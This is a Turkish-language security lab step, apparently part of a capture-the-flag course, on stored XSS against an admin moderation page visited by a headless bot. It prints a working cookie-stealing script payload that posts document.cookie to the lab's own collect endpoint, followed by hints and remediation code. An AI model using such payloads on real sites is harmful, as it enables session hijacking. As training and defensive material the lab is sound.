# Adım 4 — İstemci Taraflı Kod Enjeksiyonu (Stored XSS)

## Senaryo
Ürün yorumları temizlenmeden (sanitization) yönetici moderasyon sayfasında HTML olarak
işleniyor. Oturum çerezinde `HttpOnly` bayrağı yok. Arka planda çalışan **Sanal Yönetici
Botu** (Playwright/headless Chromium) moderasyon sayfasını her 10 saniyede bir ziyaret eder.

## Görev
1. Yönetici olarak bir ürün yorumu kaydedin ve içine zararlı bir JavaScript payload'u enjekte edin.
2. Payload, botun çerezini laboratuvarın `/api/v1/collect` uç noktasına göndersin.
3. Yakalanan çerez bilgisiyle gelen bayrağı (Flag 4) alın.

## Örnek payload
```html
<script>fetch('/api/v1/collect?cookie='+encodeURIComponent(document.cookie))</script>
```
Bot sayfayı açtığında `document.cookie` (HttpOnly olmadığı için okunabilir) laboratuvarın
toplama uç noktasına gönderilir. Panel, çerez yakalanana kadar `/api/v1/capture` adresini
yoklar.

### İzolasyon notu
Bot yalnızca iki adrese istek atabilir: `/bot/reviews` ve `/api/v1/collect`. Diğer tüm
istekler (`context.route` ile) iptal edilir; böylece enjekte edilen kod iç servislere veya
dış internete ulaşamaz. Container'ın dış ağ erişimi de kapalıdır.

## Kademeli ipuçları
1. **Kavramsal:** Depolanan HTML, ayrıcalıklı bir ziyaretçi onu görüntülediğinde koda dönüşebilir.
2. **Yönlendirici:** `HttpOnly` olmadığı için sahte `session_id` çerezi okunabilir.
3. **Teknik:** Aşağıdaki örnek `document.cookie` değerini aynı kaynaktaki toplayıcıya gönderir.

## Güvenli kod (remediation)
```js
// Zafiyetli: ham HTML + HttpOnly'siz çerez
reviews.innerHTML = review.content;
setCookie('session_id', token);

// Güvenli: metin olarak yaz + güvenli çerez bayrakları
reviews.textContent = review.content;
setCookie('session_id', token, { httpOnly: true, secure: true, sameSite: 'strict' });
// Gereken zengin HTML için bakımlı bir allowlist ile sanitize edin; CSP ekleyin.
```

**Alınacak önlemler:** Güvenilmeyen yorumları metin olarak işleyin. Zengin HTML gerekiyorsa
bakımlı bir allowlist ile temizleyin. `HttpOnly`, `Secure` ve `SameSite` çerezleri kullanın;
derinlemesine savunma için kısıtlayıcı bir CSP ekleyin.

## Kaynak kod
- Zafiyet: `server/target.mjs` → `moderationPage()` (ham HTML), `/bot/reviews` çerezi (HttpOnly yok)
- Bot: `server/bot.mjs`
